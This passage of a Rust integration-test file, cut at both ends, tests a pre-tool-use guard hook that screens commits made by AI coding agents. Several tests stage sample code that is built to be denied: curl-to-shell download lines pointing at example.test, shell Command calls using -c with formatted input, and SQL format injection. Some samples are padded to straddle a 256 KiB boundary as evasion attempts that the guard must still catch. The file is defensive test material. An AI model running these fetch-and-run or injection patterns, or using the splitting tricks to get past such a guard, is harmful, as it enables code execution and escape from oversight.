        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "staged .unwrap() inside existing #[cfg(test)] >100 lines below attr must allow"
    );

    // 2. `git commit -am` (Worktree source) with test-only `.unwrap()` MUST ALLOW, while adding a
    //    production `.unwrap()` in the same >520 KiB file MUST DENY.
    assert!(
        parse_decision(&run_ag(
            &home,
            &repo,
            "pre-tool-use",
            &commit_all_payload,
            &[]
        ))
        .is_none(),
        "commit -am with .unwrap() inside existing #[cfg(test)] must allow"
    );
    let prod_bad = staged_test_edit.replacen(
        "pub fn prod_ok() -> i32 { 1 }\n",
        "pub fn prod_ok() -> i32 { Some(1).unwrap() }\n",
        1,
    );
    fs::write(repo.join("src_big.rs"), &prod_bad).unwrap();
    let (pdec, preason) = parse_decision(&run_ag(
        &home,
        &repo,
        "pre-tool-use",
        &commit_all_payload,
        &[],
    ))
    .expect("commit -am adding production .unwrap() must deny");
    assert_eq!(pdec, "deny");
    assert!(preason.contains("store_unwrap"), "reason={preason}");

    // Reset src_big.rs cleanly before testing >256 KiB split-line multi-token carry.
    run_git(&["reset", "-q", "--hard", "HEAD"]);

    // 3a. >260 KiB commented shell line MUST ALLOW (comment prefix carried across split).
    let long_url_pad = "a".repeat(265 * 1024);
    let dl_cmd = "curl ";
    let pipe_sh = "| sh";
    let commented_split = format!("# {dl_cmd}https://example.test/{long_url_pad} {pipe_sh}\n");
    fs::write(repo.join("comment_only.sh"), &commented_split).unwrap();
    run_git(&["add", "comment_only.sh"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "commented >260 KiB split shell line must not false-positive"
    );

    // 3b. >260 KiB active split shell command MUST DENY (`curl_pipe_shell`).
    let split_dl = format!("{dl_cmd}https://example.test/{long_url_pad} {pipe_sh}\n");
    fs::write(repo.join("split_pipe.sh"), &split_dl).unwrap();
    run_git(&["add", "split_pipe.sh"]);
    let (cdec, creason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("split shell download piped across >260 KiB line must deny");
    assert_eq!(cdec, "deny");
    assert!(creason.contains("curl_pipe_shell"), "reason={creason}");

    // 3c. >260 KiB Rust `format!("SELECT ... <265 KiB> ... '{}'", x)` MUST DENY (`sql_format_injection`).
    run_git(&["reset", "-q", "HEAD", "--", "split_pipe.sh"]);
    let split_sql = format!(
        "pub fn q(x: &str) -> String {{ {}!(\"SELECT * FROM t WHERE a = '{long_url_pad}' AND b = '{{}}'\", x) }}\n",
        "format"
    );
    fs::write(repo.join("split_sql.rs"), &split_sql).unwrap();
    run_git(&["add", "split_sql.rs"]);
    let (qdec, qreason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("format! + SELECT + >260 KiB + placeholder across split Rust line must deny");
    assert_eq!(qdec, "deny");
    assert!(qreason.contains("sql_format_injection"), "reason={qreason}");

    // 3d. >260 KiB workflow `uses:` with unpinned tag followed by >260 KiB comment MUST DENY.
    run_git(&["reset", "-q", "HEAD", "--", "split_sql.rs"]);
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();
    let wf_line = format!("      - uses: acme/{long_url_pad}@v1 # trailing {long_url_pad}\n");
    fs::write(repo.join(".github/workflows/ci.yml"), &wf_line).unwrap();
    run_git(&["add", ".github/workflows/ci.yml"]);
    let (wdec, wreason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("unpinned workflow uses with long path and long comment must deny");
    assert_eq!(wdec, "deny");
    assert!(wreason.contains("gha_unpinned_action"), "reason={wreason}");
}

#[test]
fn git_quoted_rust_paths_retain_screening_and_seeding() {
    let tmp = TempDir::new().unwrap();
    let home = tmp.path().join("home");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join(".myelum")).unwrap();
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::write(repo.join(".myelum/guard-strict"), "").unwrap();

    let run_git = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .current_dir(&repo)
            .args(args)
            .env("GIT_AUTHOR_NAME", "test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            .output()
            .expect("git");
        assert!(out.status.success(), "git {args:?}: {:?}", out.stderr);
    };
    run_git(&["init", "-q"]);
    fs::write(repo.join("README.md"), "init\n").unwrap();
    run_git(&["add", "README.md"]);
    run_git(&["commit", "-q", "-m", "init"]);

    let commit_payload = json!({
        "cwd": repo.to_str().unwrap(),
        "workspacePaths": [repo.to_str().unwrap()],
        "toolCall": {
            "name": "run_command",
            "args": { "CommandLine": "git commit -m 'quoted path'" }
        }
    });

    // 1. Filenames with tab and quote are C-quoted by git even with core.quotepath=false.
    for rel in ["src/tab\tname.rs", "src/quote\"name.rs"] {
        fs::write(repo.join(rel), "pub fn bad() { unsafe { boom(); } }\n").unwrap();
        run_git(&["add", rel]);
        let (dec, reason) =
            parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
                .unwrap_or_else(|| panic!("quoted Rust path {rel:?} must catch unsafe"));
        assert_eq!(dec, "deny");
        assert!(reason.contains("forbid_unsafe"), "reason={reason}");
        run_git(&["reset", "-q", "HEAD", "--", rel]);
    }

    // 2. Quoted Rust path (>520 KiB) also seeds existing #[cfg(test)] scope cleanly.
    let mut big_rs = String::from("pub fn prod_ok() -> i32 { 1 }\n");
    for i in 0..10_000 {
        big_rs.push_str(&format!(
            "// prod_filler_{i:05}_0123456789abcdef0123456789\n"
        ));
    }
    big_rs.push_str("#[cfg(test)]\nmod quoted_tests {\n");
    for i in 0..120 {
        big_rs.push_str(&format!("    // test_pad_{i:03}\n"));
    }
    big_rs.push_str("    fn t() {\n        let x = Some(1);\n        let _ = x;\n    }\n}\n");
    let tab_rel = "src/tab\tseeded.rs";
    fs::write(repo.join(tab_rel), &big_rs).unwrap();
    run_git(&["add", tab_rel]);
    run_git(&["commit", "-q", "-m", "add tab seeded"]);

    let edited = big_rs.replacen(
        "        let _ = x;\n",
        "        assert_eq!(x.unwrap(), 1);\n",
        1,
    );
    fs::write(repo.join(tab_rel), &edited).unwrap();
    run_git(&["add", tab_rel]);
    fs::write(repo.join(tab_rel), format!("// diverge\n{edited}")).unwrap();
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "quoted Rust path edit inside #[cfg(test)] must seed cleanly and allow"
    );
}

#[test]
fn git_postimage_seeding_failures_propagate_under_guard_policy() {
    let td = non_temp_dir();
    let home = td.path().join("home");
    let repo = td.path().join("repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join("src")).unwrap();

    let run_git = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .current_dir(&repo)
            .args(args)
            .env("GIT_AUTHOR_NAME", "test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            .output()
            .expect("git");
        assert!(out.status.success(), "git {args:?}: {:?}", out.stderr);
    };
    run_git(&["init", "-q"]);

    // >64 MiB postimage hunk inside #[cfg(test)] exceeds 64 MiB seeding cap -> propagates error
    // under applicable guard policy (closed, strict, warn, open, Codex) without false prod deny.
    let line_64 = "// 0123456789abcdef0123456789abcdef0123456789abcdef0123456789ab\n";
    assert_eq!(line_64.len(), 64);
    let mut huge_rs = String::with_capacity(65 * 1024 * 1024 + 512);
    for _ in 0..(1_048_576 + 1024) {
        huge_rs.push_str(line_64);
    }
    huge_rs.push_str("#[cfg(test)]\nmod huge_t {\n    fn f() { let x = Some(1); let _ = x; }\n}\n");
    fs::write(repo.join("src/huge_cap.rs"), &huge_rs).unwrap();
    run_git(&["add", "src/huge_cap.rs"]);
    run_git(&["commit", "-q", "-m", "add >64MiB rs"]);

    let huge_edited = huge_rs.replacen("let _ = x;", "let _ = x.unwrap();", 1);
    fs::write(repo.join("src/huge_cap.rs"), &huge_edited).unwrap();
    run_git(&["add", "src/huge_cap.rs"]);

    let ag_commit = json!({
        "cwd": repo.to_str().unwrap(),
        "workspacePaths": [repo.to_str().unwrap()],
        "toolCall": {
            "name": "run_command",
            "args": { "CommandLine": "git commit -m 'over 64MiB cap'" }
        }
    });
    let codex_commit = json!({
        "cwd": repo.to_str().unwrap(),
        "tool_name": "Bash",
        "tool_input": { "command": "git commit -m 'over 64MiB cap'" }
    });
    let (cdec, creason) = parse_decision(&run_ag(
        &home,
        &repo,
        "pre-tool-use",
        &ag_commit,
        &[("MYELUM_GUARD_ON_ERROR", "closed")],
    ))
    .expect("closed mode must deny >64 MiB seeding cap");
    assert_eq!(cdec, "deny");
    assert!(creason.contains("64 MiB"), "reason={creason}");

    let (wdec, wreason) = parse_decision(&run_ag(
        &home,
        &repo,
        "pre-tool-use",
        &ag_commit,
        &[("MYELUM_GUARD_ON_ERROR", "warn")],
    ))
    .expect("warn mode must ask on >64 MiB seeding cap");
    assert_eq!(wdec, "ask");
    assert!(wreason.contains("64 MiB"), "reason={wreason}");

    let open_out = run_ag(
        &home,
        &repo,
        "pre-tool-use",
        &ag_commit,
        &[("MYELUM_GUARD_ON_ERROR", "open")],
    );
    assert!(
        parse_decision(&open_out).is_none(),
        "open mode must allow with diag instead of falsely denying test unwrap"
    );
    assert!(String::from_utf8_lossy(&open_out.stderr).contains("64 MiB"));

    let codex_closed = run_codex(
        &home,
        &repo,
        "pre-tool-use",
        &codex_commit,
        &[("MYELUM_GUARD_ON_ERROR", "closed")],
    );
    let cv: Value = serde_json::from_slice(&codex_closed.stdout).expect("codex deny json");
    assert_eq!(cv["hookSpecificOutput"]["permissionDecision"], "deny");

    fs::create_dir_all(repo.join(".myelum")).unwrap();
    fs::write(repo.join(".myelum/guard-strict"), "").unwrap();
    let (sdec, sreason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("guard-strict must deny >64 MiB seeding cap");
    assert_eq!(sdec, "deny");
    assert!(sreason.contains("64 MiB"), "reason={sreason}");
    fs::remove_file(repo.join(".myelum/guard-strict")).unwrap();

    // Open mode with another file containing curl|sh must STILL deny curl_pipe_shell!
    let bad_sh = concat!("curl", " https://example.test/x ", "| sh\n");
    fs::write(repo.join("z_bad.sh"), bad_sh).unwrap();
    run_git(&["add", "z_bad.sh"]);
    let (bdec, breason) = parse_decision(&run_ag(
        &home,
        &repo,
        "pre-tool-use",
        &ag_commit,
        &[("MYELUM_GUARD_ON_ERROR", "open")],
    ))
    .expect("other file universal rule must still deny even if earlier file hit seed cap");
    assert_eq!(bdec, "deny");
    assert!(breason.contains("curl_pipe_shell"), "reason={breason}");
}

#[test]
fn git_stream_split_rust_lookahead_workflow_sha_and_split_cfg_test_attr() {
    let tmp = TempDir::new().unwrap();
    let home = tmp.path().join("home");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join(".myelum")).unwrap();
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();
    fs::write(repo.join(".myelum/guard-strict"), "").unwrap();

    let run_git = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .current_dir(&repo)
            .args(args)
            .env("GIT_AUTHOR_NAME", "test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            .output()
            .expect("git");
        assert!(out.status.success(), "git {args:?}: {:?}", out.stderr);
    };
    run_git(&["init", "-q"]);
    fs::write(repo.join("README.md"), "init\n").unwrap();
    run_git(&["add", "README.md"]);
    run_git(&["commit", "-q", "-m", "init"]);

    let commit_payload = json!({
        "cwd": repo.to_str().unwrap(),
        "workspacePaths": [repo.to_str().unwrap()],
        "toolCall": {
            "name": "run_command",
            "args": { "CommandLine": "git commit -m 'split edge cases'" }
        }
    });
    let ws_265k = " ".repeat(265 * 1024);
    let cmd_new = concat!("Command::", "new");
    let dash_c = concat!("\"-", "c\"");
    let fmt_mac = concat!("form", "at!");

    // 1a. Split Rust line with shell Command followed by -c and format! on next lines -> DENY!
    let sh_split = format!(
        "pub fn run(u: &str) {{\n    let _ = {cmd_new}(\"sh\"){ws_265k}\n        .arg({dash_c})\n        .arg({fmt_mac}(\"echo {{u}}\"));\n}}\n"
    );
    fs::write(repo.join("sh_split.rs"), &sh_split).unwrap();
    run_git(&["add", "sh_split.rs"]);
    let (sdec, sreason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("split shell Command with following -c/format! must deny");
    assert_eq!(sdec, "deny");
    assert!(
        sreason.contains("shell_command_injection"),
        "reason={sreason}"
    );
    run_git(&["reset", "-q", "HEAD", "--", "sh_split.rs"]);

    // 1b. Normal shell Command followed by >265 KiB split line with -c and format! -> DENY!
    let sh_norm_then_split = format!(
        "pub fn run2(u: &str) {{\n    let _ = {cmd_new}(\"sh\")\n        {ws_265k}.arg({dash_c}).arg({fmt_mac}(\"echo {{u}}\"));\n}}\n"
    );
    fs::write(repo.join("sh_split2.rs"), &sh_norm_then_split).unwrap();
    run_git(&["add", "sh_split2.rs"]);
    let (s2dec, s2reason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("normal shell Command followed by split -c/format! must deny");
    assert_eq!(s2dec, "deny");
    assert!(
        s2reason.contains("shell_command_injection"),
        "reason={s2reason}"
    );
    run_git(&["reset", "-q", "HEAD", "--", "sh_split2.rs"]);

    // 1c. Split git Command with scrubbing on following lines -> ALLOW; without -> DENY!
    let git_scrubbed = format!(
        "pub fn g() {{\n    let mut c = {cmd_new}(\"git\");{ws_265k}\n    c.env_remove(\"GIT_DIR\");\n    c.env_remove(\"GIT_WORK_TREE\");\n}}\n"
    );
    fs::write(repo.join("git_ok.rs"), &git_scrubbed).unwrap();
    run_git(&["add", "git_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "split git Command with following env_remove must allow"
    );
    run_git(&["reset", "-q", "HEAD", "--", "git_ok.rs"]);

    let git_unscrubbed =
        format!("pub fn g() {{\n    let _ = {cmd_new}(\"git\");{ws_265k}\n    let _ = 1;\n}}\n");
    fs::write(repo.join("git_bad.rs"), &git_unscrubbed).unwrap();
    run_git(&["add", "git_bad.rs"]);
    let (gdec, greason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("split git Command without scrubbing must deny");
    assert_eq!(gdec, "deny");
    assert!(greason.contains("git_env_leak"), "reason={greason}");
    run_git(&["reset", "-q", "HEAD", "--", "git_bad.rs"]);

    // 2. Workflow `uses:` with 40-hex SHA crossing the 256 KiB split boundary (12 hex + 28 hex).
    let wf_prefix = "      - uses: ";
    let wf_action = "actions/checkout@";
    let sha_head = "11bd71901bbe";
    let sha_tail = "5b1630ceea73d27597364c9b6839";
    let pad_len = (256 * 1024) - 1 - wf_prefix.len() - wf_action.len() - sha_head.len();
    let pad = " ".repeat(pad_len);
    let pinned_wf = format!("{wf_prefix}{pad}{wf_action}{sha_head}{sha_tail}\n");
    fs::write(repo.join(".github/workflows/ci.yml"), &pinned_wf).unwrap();
    run_git(&["add", ".github/workflows/ci.yml"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "pinned 40-hex workflow SHA crossing 256 KiB split must allow"
    );

    // 39-hex SHA crossing boundary, non-hex crossing boundary, and 39-hex + >265 KiB spaces -> DENY.
    for bad_wf in [
        format!("{wf_prefix}{pad}{wf_action}{sha_head}{}\n", &sha_tail[..27]),
        format!("{wf_prefix}{pad}{wf_action}{sha_head}v4\n"),
        format!(
            "{wf_prefix}{wf_action}{sha_head}{}{ws_265k}\n",
            &sha_tail[..27]
        ),
    ] {
        fs::write(repo.join(".github/workflows/ci.yml"), &bad_wf).unwrap();
        run_git(&["add", ".github/workflows/ci.yml"]);
        let (udec, ureason) =
            parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
                .expect("unpinned workflow ref crossing split must deny");
        assert_eq!(udec, "deny");
        assert!(ureason.contains("gha_unpinned_action"), "reason={ureason}");
    }
    run_git(&["reset", "-q", "HEAD", "--", ".github/workflows/ci.yml"]);

    // 3. Postimage `#[cfg(test)]` split right after `#[cfg(` across 256 KiB chunk boundary!
    let attr_lead = " ".repeat((256 * 1024) - "#[cfg(".len());
    let mut split_attr_rs = String::from("pub fn ok() -> i32 { 1 }\n");
    for i in 0..10_000 {
        split_attr_rs.push_str(&format!("// prod_line_{i:05}_0123456789abcdef0123456789\n"));
    }
    split_attr_rs.push_str(&format!(
        "{attr_lead}#[cfg(test)]\nmod split_attr_tests {{\n"
    ));
    for i in 0..120 {
        split_attr_rs.push_str(&format!("    // test_pad_{i:03}\n"));
    }
    split_attr_rs
        .push_str("    fn t() {\n        let x = Some(1);\n        let _ = x;\n    }\n}\n");
    fs::write(repo.join("split_attr.rs"), &split_attr_rs).unwrap();
    run_git(&["add", "split_attr.rs"]);
    run_git(&["commit", "-q", "-m", "base split attr"]);

    let split_attr_edit = split_attr_rs.replacen(
        "        let _ = x;\n",
        "        assert_eq!(x.unwrap(), 1);\n",
        1,
    );
    fs::write(repo.join("split_attr.rs"), &split_attr_edit).unwrap();
    run_git(&["add", "split_attr.rs"]);
    fs::write(
        repo.join("split_attr.rs"),
        format!("// diverge\n{split_attr_edit}"),
    )
    .unwrap();
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[])).is_none(),
        "postimage #[cfg( | test)] split across 256 KiB boundary must seed test scope and allow"
    );

    // Also verify #[cfg(any(test, <265 KiB spaces> feature = "prod"))] still denies prod .unwrap()!
    let cfg_any_rs = split_attr_edit.replacen(
        "#[cfg(test)]",
        &format!("#[cfg(any(test, {ws_265k} feature = \"prod\"))]"),
        1,
    );
    fs::write(repo.join("split_attr.rs"), &cfg_any_rs).unwrap();
    run_git(&["add", "split_attr.rs"]);
    let (adec, areason) =
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &commit_payload, &[]))
            .expect("split #[cfg(any(test, ...))] must not suppress prod .unwrap()");
    assert_eq!(adec, "deny");
    assert!(areason.contains("store_unwrap"), "reason={areason}");
}

#[test]
fn git_stream_r8_uses_missing_at_intervening_backward_queue_and_diff_error_policy() {
    let tmp = TempDir::new().unwrap();
    let home = tmp.path().join("home");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(repo.join(".myelum")).unwrap();
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();
    fs::create_dir_all(repo.join("src/core")).unwrap();
    fs::write(repo.join(".myelum/guard-strict"), "").unwrap();

    let run_git = |dir: &Path, args: &[&str]| {
        let out = std::process::Command::new("git")
            .current_dir(dir)
            .args(args)
            .env("GIT_AUTHOR_NAME", "test")
            .env("GIT_AUTHOR_EMAIL", "test@example.invalid")
            .env("GIT_COMMITTER_NAME", "test")
            .env("GIT_COMMITTER_EMAIL", "test@example.invalid")
            .output()
            .expect("git");
        assert!(out.status.success(), "git {args:?}: {:?}", out.stderr);
    };
    run_git(&repo, &["init", "-q"]);
    fs::write(repo.join("README.md"), "init\n").unwrap();
    run_git(&repo, &["add", "README.md"]);
    run_git(&repo, &["commit", "-q", "-m", "init"]);

    let commit_payload = |dir: &Path, cmd: &str| {
        json!({
            "cwd": dir.to_str().unwrap(),
            "workspacePaths": [dir.to_str().unwrap()],
            "toolCall": { "name": "run_command", "args": { "CommandLine": cmd } }
        })
    };
    let ag_commit = commit_payload(&repo, "git commit -m 'r8'");
    let ws_265k = " ".repeat(265 * 1024);
    let pad_265k = "a".repeat(265 * 1024);
    let cmd_new = concat!("Command::", "new");
    let dash_c = concat!("\"-", "c\"");
    let fmt_mac = concat!("form", "at!");
    let rd_end = concat!(".read_to_", "end");

    // 1. Workflow `uses:` without `@` rejected in ordinary write_file AND across >256 KiB splits;
    //    empty / quoted-empty / local ./ / docker:// allow.
    let wf_file = repo.join(".github/workflows/r8.yml");
    for bad_wf in [
        "      - uses: actions/checkout\n".to_owned(),
        "      - uses: \"actions/checkout\" # comment\n".to_owned(),
        format!("      - uses: actions/checkout # {pad_265k}\n"),
        format!("      - uses: acme/{pad_265k}\n"),
        format!("      - uses: a/b # {pad_265k}\n"),
        format!("      - uses: \" {ws_265k} \"\n"),
    ] {
        fs::write(&wf_file, &bad_wf).unwrap();
        run_git(&repo, &["add", ".github/workflows/r8.yml"]);
        let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
            .unwrap_or_else(|| panic!("missing-@ workflow uses must deny: len={}", bad_wf.len()));
        assert_eq!(dec, "deny");
        assert!(reason.contains("gha_unpinned_action"), "reason={reason}");
    }
    let wf_write_bad = json!({
        "workspacePaths": [repo.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": wf_file.to_str().unwrap(),
                "Content": "steps:\n  - uses: actions/checkout\n"
            }
        }
    });
    let (wdec, wreason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &wf_write_bad, &[]))
        .expect("ordinary write_file uses without @ must deny");
    assert_eq!(wdec, "deny");
    assert!(wreason.contains("gha_unpinned_action"), "reason={wreason}");

    for ok_wf in [
        format!("      - uses: \"\"   {ws_265k}\n"),
        format!("      - uses: \"\"   # {pad_265k}\n"),
        format!("      - uses: ./{pad_265k}\n"),
        format!("      - uses: docker://{pad_265k}\n"),
    ] {
        fs::write(&wf_file, &ok_wf).unwrap();
        run_git(&repo, &["add", ".github/workflows/r8.yml"]);
        assert!(
            parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
            "empty/exempt split workflow uses must allow"
        );
    }
    run_git(
        &repo,
        &["reset", "-q", "HEAD", "--", ".github/workflows/r8.yml"],
    );

    // 2. Intervening normal lines before a split line retained for shell_command_injection & git_env_leak.
    let sh_intervening = format!(
        "pub fn run(u: &str) {{\n    let _ = {cmd_new}(\"sh\")\n        .arg({dash_c})\n        .env(\"K\", \"V\")\n        {ws_265k}.arg({fmt_mac}(\"echo {{u}}\"));\n}}\n"
    );
    fs::write(repo.join("src/sh_mid.rs"), &sh_intervening).unwrap();
    run_git(&repo, &["add", "src/sh_mid.rs"]);
    let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("normal Command::new(sh) + intervening -c + split format! must deny");
    assert_eq!(dec, "deny");
    assert!(
        reason.contains("shell_command_injection"),
        "reason={reason}"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/sh_mid.rs"]);

    let git_scrub_split = format!(
        "pub fn g() {{\n    let mut c = {cmd_new}(\"git\");\n    c.arg(\"status\");\n    c.env_clear(); // {pad_265k}\n}}\n"
    );
    fs::write(repo.join("src/git_mid_ok.rs"), &git_scrub_split).unwrap();
    run_git(&repo, &["add", "src/git_mid_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
        "normal Command::new(git) scrubbed on later split line must allow"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/git_mid_ok.rs"]);

    // 3. Backward-looking Rust rules across splits in BOTH directions.
    let norm_stdin_split_read = format!(
        "pub fn r(buf: &mut Vec<u8>) {{\n    let mut s = std::io::stdin();\n    let _ = s{rd_end}(buf); // {pad_265k}\n}}\n"
    );
    fs::write(repo.join("src/rd1.rs"), &norm_stdin_split_read).unwrap();
    run_git(&repo, &["add", "src/rd1.rs"]);
    let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("normal stdin() + split read_to_end must deny");
    assert_eq!(dec, "deny");
    assert!(reason.contains("unbounded_read_to_end"), "reason={reason}");
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/rd1.rs"]);

    let norm_take_split_read = format!(
        "pub fn r(buf: &mut Vec<u8>) {{\n    let mut s = std::io::stdin().take(1024);\n    let _ = s{rd_end}(buf); // {pad_265k}\n}}\n"
    );
    fs::write(repo.join("src/rd1_ok.rs"), &norm_take_split_read).unwrap();
    run_git(&repo, &["add", "src/rd1_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
        "normal stdin().take() + split read_to_end must allow"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/rd1_ok.rs"]);

    let split_stdin_norm_read = format!(
        "pub fn r(buf: &mut Vec<u8>) {{\n    let mut s = std::io::stdin(); // {pad_265k}\n    let _ = s{rd_end}(buf);\n}}\n"
    );
    fs::write(repo.join("src/rd2.rs"), &split_stdin_norm_read).unwrap();
    run_git(&repo, &["add", "src/rd2.rs"]);
    let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("split stdin() + normal read_to_end must deny");
    assert_eq!(dec, "deny");
    assert!(reason.contains("unbounded_read_to_end"), "reason={reason}");
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/rd2.rs"]);

    let split_take_norm_read = format!(
        "pub fn r(buf: &mut Vec<u8>) {{\n    let mut s = std::io::stdin().take(1024); // {pad_265k}\n    let _ = s{rd_end}(buf);\n}}\n"
    );
    fs::write(repo.join("src/rd2_ok.rs"), &split_take_norm_read).unwrap();
    run_git(&repo, &["add", "src/rd2_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
        "split stdin().take() + normal read_to_end must allow"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/rd2_ok.rs"]);

    // Normal allow(clippy::unwrap_used) <-> split .unwrap(), plus std::fs:: core_purity_breach preserved.
    let allow_split_unwrap = format!(
        "#[allow(clippy::unwrap_used)]\npub fn ok() -> i32 {{\n    let _ = \"{pad_265k}\"; Some(1).unwrap()\n}}\n"
    );
    fs::write(repo.join("src/uw_ok.rs"), &allow_split_unwrap).unwrap();
    run_git(&repo, &["add", "src/uw_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
        "normal allow(clippy::unwrap_used) + split .unwrap() must allow"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/uw_ok.rs"]);

    let split_core_fs =
        format!("pub fn bad_core() {{\n    let _ = std::fs::read(\"x\"); // {pad_265k}\n}}\n");
    fs::write(repo.join("src/core/pure.rs"), &split_core_fs).unwrap();
    run_git(&repo, &["add", "src/core/pure.rs"]);
    let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("split std::fs::read in src/core/ must still deny core_purity_breach");
    assert_eq!(dec, "deny");
    assert!(reason.contains("core_purity_breach"), "reason={reason}");
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/core/pure.rs"]);

    // 4. Nine consecutive split lines containing Command::new("git"), scrubbed by env_clear() on line 10.
    let mut nine_git = String::from("pub fn nine() {\n");
    for i in 0..9 {
        nine_git.push_str(&format!(
            "    let mut c{i} = {cmd_new}(\"git\"); // {pad_265k}\n"
        ));
    }
    let nine_scrubbed = format!("{nine_git}    c0.env_clear();\n}}\n");
    fs::write(repo.join("src/nine_ok.rs"), &nine_scrubbed).unwrap();
    run_git(&repo, &["add", "src/nine_ok.rs"]);
    assert!(
        parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[])).is_none(),
        "9 consecutive split Command::new(git) lines followed by env_clear() must not prematurely deny"
    );
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/nine_ok.rs"]);

    let nine_unscrubbed = format!("{nine_git}    let _ = 0;\n}}\n");
    fs::write(repo.join("src/nine_bad.rs"), &nine_unscrubbed).unwrap();
    run_git(&repo, &["add", "src/nine_bad.rs"]);
    let (dec, reason) = parse_decision(&run_ag(&home, &repo, "pre-tool-use", &ag_commit, &[]))
        .expect("9 consecutive unscrubbed split Command::new(git) lines must deny");
    assert_eq!(dec, "deny");
    assert!(reason.contains("git_env_leak"), "reason={reason}");
    run_git(&repo, &["reset", "-q", "HEAD", "--", "src/nine_bad.rs"]);

    // 5. Git diff failure (non-git dir / spawn failure) obeys error policy across AG & Codex;
    //    unborn repo HEAD->--cached fallback still works!
    let non_git = tmp.path().join("non-git");
    fs::create_dir_all(&non_git).unwrap();
    let ng_ag = commit_payload(&non_git, "git commit -m 'x'");
    let ng_codex = json!({
        "cwd": non_git.to_str().unwrap(),
        "tool_name": "Bash",
        "tool_input": { "command": "git commit -m 'x'" }
    });
    let (dec, reason) = parse_decision(&run_ag(
        &home,
        &non_git,
        "pre-tool-use",
        &ng_ag,
        &[("MYELUM_GUARD_ON_ERROR", "closed")],
    ))
    .expect("closed mode must deny when git diff fails");
    assert_eq!(dec, "deny");
    assert!(reason.contains("git diff"), "reason={reason}");

    let (wdec, _) = parse_decision(&run_ag(
        &home,
        &non_git,
        "pre-tool-use",
        &ng_ag,
        &[("MYELUM_GUARD_ON_ERROR", "warn")],
    ))
    .expect("warn mode must ask when git diff fails");
    assert_eq!(wdec, "ask");

    let open_out = run_ag(
        &home,
        &non_git,
        "pre-tool-use",
        &ng_ag,
        &[("MYELUM_GUARD_ON_ERROR", "open")],
    );
    assert!(parse_decision(&open_out).is_none());
    assert!(String::from_utf8_lossy(&open_out.stderr).contains("git diff"));

    let cx_closed = run_codex(
        &home,
        &non_git,
        "pre-tool-use",
        &ng_codex,
